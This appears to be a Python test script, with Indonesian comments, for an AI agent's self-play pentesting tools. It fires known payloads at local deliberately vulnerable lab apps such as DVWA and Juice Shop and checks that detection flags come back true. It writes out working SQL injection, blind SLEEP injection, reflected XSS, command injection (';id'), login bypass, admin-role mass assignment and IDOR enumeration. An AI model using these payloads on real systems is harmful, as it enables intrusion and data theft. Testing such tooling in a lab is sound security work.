import json, sys
sys.path.insert(0, "/home/ubuntu")
import agentic_selfplay_vllm as H

# (label, tool, args, flag_key) — tes tiap vektor pakai payload terbukti, cek flag true
TESTS = [
    ("DVWA sqli",       "test_param", {"url": H.DVWA+"/vulnerabilities/sqli/?id=1&Submit=Submit", "param": "id", "payload": "' OR '1'='1"}, "sqli_dump_confirmed"),
    ("DVWA sqli_err",   "test_param", {"url": H.DVWA+"/vulnerabilities/sqli/?id=1&Submit=Submit", "param": "id", "payload": "'"}, "sql_error_signature"),
    ("DVWA sqli_blind", "test_param", {"url": H.DVWA+"/vulnerabilities/sqli_blind/?id=1&Submit=Submit", "param": "id", "payload": "1' AND SLEEP(5)-- -"}, "sql_time_blind_confirmed"),
    ("DVWA xss_r",      "test_param", {"url": H.DVWA+"/vulnerabilities/xss_r/?name=hello", "param": "name", "payload": "<script>alert(1)</script>"}, "xss_unescaped_confirmed"),
    ("DVWA exec",       "test_cmd_inject", {"url": H.DVWA+"/vulnerabilities/exec/", "param": "ip", "payload": "127.0.0.1;id"}, "cmd_injection_confirmed"),
    ("Juice login",     "test_login", {"url": "http://localhost:3000/rest/user/login", "payload": "' OR 1=1--"}, "auth_bypass_confirmed"),
    ("Juice mass",      "test_mass_assignment", {"url": "http://localhost:3000/api/Users", "evil_field": "role", "evil_value": "admin"}, "mass_assignment_confirmed"),
    ("VAmPI debug",     "http", {"url": H.VAMPI+"/users/v1/_debug", "method": "GET"}, "info_leak_confirmed"),
    ("XVWA sqli",       "test_param", {"url": H.XVWA+"/xvwa/vulnerabilities/sqli/?item=1", "param": "item", "payload": "' OR '1'='1"}, "sqli_dump_confirmed"),
    ("XVWA sqli_err",   "test_param", {"url": H.XVWA+"/xvwa/vulnerabilities/sqli/?item=1", "param": "item", "payload": "'"}, "sql_error_signature"),
    ("XVWA xss",        "test_param", {"url": H.XVWA+"/xvwa/vulnerabilities/reflected_xss/?item=x", "param": "item", "payload": "<script>alert(1)</script>"}, "xss_unescaped_confirmed"),
    ("XVWA cmdi",       "test_cmd_inject", {"url": H.XVWA+"/xvwa/vulnerabilities/cmdi/", "param": "target", "payload": "127.0.0.1;id", "method": "POST"}, "cmd_injection_confirmed"),
    ("bWAPP sqli",      "test_param", {"url": H.BWAPP+"/sqli_1.php?title=x&action=search", "param": "title", "payload": "' OR '1'='1"}, "sql_error_signature"),
    ("bWAPP xss",       "test_param", {"url": H.BWAPP+"/xss_get.php?firstname=x&lastname=y&form=submit", "param": "firstname", "payload": "<script>alert(1)</script>"}, "xss_unescaped_confirmed"),
    ("Mutillidae sqli", "test_param", {"url": H.MUTILLIDAE+"/index.php?page=user-info.php&username=x&password=y&user-info-php-submit-button=View", "param": "username", "payload": "' OR '1'='1"}, "sql_error_signature"),
    ("crAPI idor",      "test_idor", {"url": "http://localhost:8888/workshop/api/shop/orders/1", "id_values": [1,2,3,4,5]}, "idor_confirmed"),
]

print("%-20s %-28s %-8s" % ("TARGET", "flag_key", "RESULT"))
for label, tool, args, fk in TESTS:
    try:
        out = H.TOOLS[tool](args)
        d = json.loads(out) if out.startswith("{") else {}
        val = d.get(fk)
        # cek flag true APAPUN kalau flag utama false
        any_true = [k for k,v in d.items() if k.endswith("_confirmed") or k=="sql_error_signature" if v is True]
        status = "OK" if val else ("ALT:"+",".join(any_true) if any_true else "DEAD")
        print("%-20s %-28s %-8s" % (label, fk, status))
    except Exception as e:
        print("%-20s %-28s ERR %s" % (label, fk, str(e)[:40]))
